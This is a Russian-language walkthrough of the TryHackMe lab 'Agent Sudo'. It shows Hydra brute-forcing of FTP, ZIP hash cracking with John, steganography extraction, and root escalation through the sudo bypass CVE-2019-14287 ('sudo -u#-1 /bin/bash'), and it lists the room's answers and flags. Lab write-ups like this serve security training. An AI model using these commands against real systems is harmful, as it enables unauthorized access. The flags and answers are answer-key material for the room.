# 💻 Agent Sudo - TryHackMe Writeup
## 📋 Информация о машине

- **Название:** Agent Sudo
- **Платформа:** TryHackMe
- **Уровень сложности:** Easy
- **Дата прохождения:** 26 декабря 2026
- **Цель:** Получить доступ к системе через FTP и стеганографию, повысить привилегии до root через CVE-2019-14287
## 🔍 Разведка (Reconnaissance)

### 1. Подключение к сети

Подключаемся к VPN TryHackMe. В логе OpenVPN виден успешный обмен ключами и получение адреса `192.168.152.89` (`Initialization Sequence Completed`).

![Nmap Scan](img/image1.png)
### 2. Сканирование портов

Запускаем Nmap по цели `10.48.128.12`. Открыто три сервиса:
- 21/tcp — vsFTPd 3.0.3 (FTP)
- 22/tcp — OpenSSH (SSH)
- 80/tcp — Apache httpd 2.4.29 (HTTP)

**Ответ на вопрос комнаты:**
- **How many open ports?** 3
### 3. Анализ веб-страницы

Открываем `http://10.48.128.12/`. На странице видим сообщение:

```
Dear agents,
Waiting for 10.48.128.12
```

Пробуем изменить User-Agent в запросе. Через Burp Suite отправляем GET-запрос с `User-Agent: C` на путь `/agent_C_attention.php`. Сервер возвращает:

```
Attention chris,

Do you still remember our deal? Please tell agent J about the stuff ASAP. 
Also, change your god damn password, is weak!

From,
Agent R
```

**Ответы на вопросы комнаты:**
- **How you redirect yourself to a secret page?** Изменение User-Agent на "C" и переход на `/agent_C_attention.php`
- **What is the agent name?** `chris`

![Nmap Scan](img/image6.png)

![Nmap Scan](img/image7.png)

## 🔎 Перечисление (Enumeration)

### 4. Брутфорс FTP

Запускаем Hydra для брутфорса FTP пользователя chris:

```
hydra -l chris -P /usr/share/wordlists/rockyou.txt 10.48.128.12 ftp -t 64
```
Гидра находит пароль: `crystal`
**Ответ на вопрос комнаты:**
- **FTP password:** `crystal`

![Nmap Scan](img/image8.png)
### 5. Доступ к FTP и анализ файлов

Подключаемся к FTP под пользователем chris:

```
ftp 10.48.128.12
```

Листинг директории показывает три файла:
- `To_agentJ.txt` (217 байт)
- `cute-alien.jpg` (33143 байт)
- `cutie.png` (34842 байт)

Скачиваем все файлы:

```
ftp> get To_agentJ.txt
ftp> get cute-alien.jpg
ftp> get cutie.png
```

Читаем `To_agentJ.txt`:

```
Dear agent J,

All these alien like photos are fake! Agent R stored the real picture inside 
your directory. Your login password is somehow stored in the fake picture. 
It shouldn't be a problem for you.

From,
Agent C
```

![Nmap Scan](img/image9.png)

### 6. Анализ изображений

Запускаем binwalk на `cutie.png`:

```
binwalk cutie.png
```
Результат показывает ZIP-архив внутри PNG:

```
DECIMAL     HEXADECIMAL    DESCRIPTION
34562       0x8702         Zip archive data, encrypted compressed size: 98, 
                           uncompressed size: 86, name: To_agentR.txt
34820       0x8804         End of Zip archive, footer length: 22

```

Извлекаем архив через foremost:

```
foremost -i cutie.png -o extracted
```

В директории `extracted/zip/` находим `00000067.zip`.

![Nmap Scan](img/image11.png)

![Nmap Scan](img/image12.png)

### 7. Взлом ZIP-архива

Конвертируем хеш ZIP и взламываем через John:

```
cd extracted/zip
zip2john 00000067.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
```
John находит пароль: `alien`

**Ответ на вопрос комнаты:**
- **Zip file password:** alien

![Nmap Scan](img/image13.png)

![Nmap Scan](img/image14.png)
### 8. Извлечение содержимого ZIP

Распаковываем архив через 7z:

```
7z x 00000067.zip
```

Вводим пароль `alien`. Извлекается файл `To_agentR.txt`:

```
Agent C,

Got it Help me! We need to send the picture to 'QXJLYTUx' as soon as possible!

By,
Agent R
```

Строка `QXJLYTUx` — это Base64. Декодируем через CyberChef или командную строку:

```
echo "QXJLYTUx" | base64 -d
```

Результат: `Area51`

![Nmap Scan](img/image15.png)

![Nmap Scan](img/image16.png)

### 9. Стеганография

Извлекаем скрытое сообщение из `cute-alien.jpg` через steghide с паролем `Area51`:

```
steghide extract -sf cute-alien.jpg -p Area51
```

Извлекается `message.txt`:

```
Hi james,

Glad you find this message. Your login password is hackerrules! 
Don't ask me why the password look cheesy, ask agent R who set this 
password for you.

Your buddy,
chris
```

**Ответы на вопросы комнаты:**

- **steg password:** `Area51`
- **Who is the other agent (in full name)?** `james`
- **SSH password:** `hackerrules`

![Nmap Scan](img/image17.png)

## 🚪 Первоначальный доступ (Initial Access)

### 10. Подключение по SSH

Подключаемся под пользователем james:

```
ssh james@10.48.128.12
```

Вводим пароль `hackerrules!`. Успешно получаем оболочку.
### 11. Чтение user flag

В домашней директории james находим `user_flag.txt`:

```
ls
cat user_flag.txt
```

Флаг: **b03d975e8c92a7c04146cfa7a5a313c7**

![Nmap Scan](img/image18.png)

Также видим файл `Alien_autospy.jpg` — это фото, связанное с инцидентом "Roswell alien autopsy".
**Ответы на вопросы комнаты:**
- **What is the user flag?** `b03d975e8c92a7c04146cfa7a5a313c7`
- **What is the incident of the photo called?** `Roswell alien autopsy`

![Nmap Scan](img/image20.png)

## ⬆️ Повышение привилегий (Privilege Escalation)

### 12. Проверка прав sudo

Проверяем права sudo для пользователя james:

```
sudo -l
```

Вывод:

```
User james may run the following commands on agent-sudo:
    (ALL, !root) /bin/bash
```

Пользователь может запускать `/bin/bash` от имени любого пользователя, кроме root. Это уязвимость CVE-2019-14287.

![Nmap Scan](img/image21.png)

### 13. Эксплуатация CVE-2019-14287

Обходим ограничение через отрицательный UID:

```
sudo -u#-1 /bin/bash
```

Получаем root-оболочку. Проверяем:

```
whoami
```

Ответ: `root`

**Ответ на вопрос комнаты:**
- **CVE number for the escalation:** `CVE-2019-14287`

![Nmap Scan](img/image23.png)
### 14. Чтение root flag

Переходим в директорию root и читаем флаг:

```
cd /root
ls
cat root.txt
```

Флаг: **b53a02f55b57d4439e3341834d70c062**

В файле также указано:

```
To Mr.hacker,

Congratulation on rooting this box. This box was designed for TryHackMe. 
Tips, always update your machine.

Your flag is b53a02f55b57d4439e3341834d70c062

By,
DesKel a.k.a Agent R
```

**Ответы на вопросы комнаты:**

- **What is the root flag?** `b53a02f55b57d4439e3341834d70c062`
- **(Bonus) Who is Agent R?** `DesKel`

![Nmap Scan](img/image24.png)

## 🏁 Заключение

Agent Sudo — это машина, демонстрирующая цепочку атак через стеганографию и неправильную конфигурацию sudo.

Цепочка атаки:

1. Nmap показывает три сервиса: FTP, SSH и HTTP
2. На веб-странице через изменение User-Agent находим скрытый путь и имя агента chris
3. Брутфорс FTP через Hydra находит пароль `crystal`
4. В FTP находим изображения и текстовый файл с подсказками
5. binwalk обнаруживает ZIP-архив внутри PNG
6. John взламывает пароль ZIP `alien`
7. Внутри ZIP находим Base64-строку, которая декодируется как `Area51`
8. steghide извлекает сообщение из JPEG с паролем `Area51`
9. Сообщение содержит SSH-пароль `hackerrules!` для пользователя james
10. sudo позволяет запускать bash от любого пользователя, кроме root
11. CVE-2019-14287 обходит это ограничение через отрицательный UID

Ключевые ошибки:

- Слабые пароли (crystal, alien, hackerrules)
- Скрытые данные в изображениях (стеганография)
- Неправильная конфигурация sudo (ALL, !root)

### 📚 Ключевые навыки:

- **Web Reconnaissance**: Поиск скрытых путей через User-Agent
- **FTP Brute-Force**: Перебор паролей через Hydra
- **Steganography**: Извлечение данных из изображений через binwalk, foremost, steghide
- **Hash Cracking**: Взлом ZIP-паролей через zip2john и John
- **Sudo Misconfiguration**: Эксплуатация CVE-2019-14287 для обхода ограничений sudo
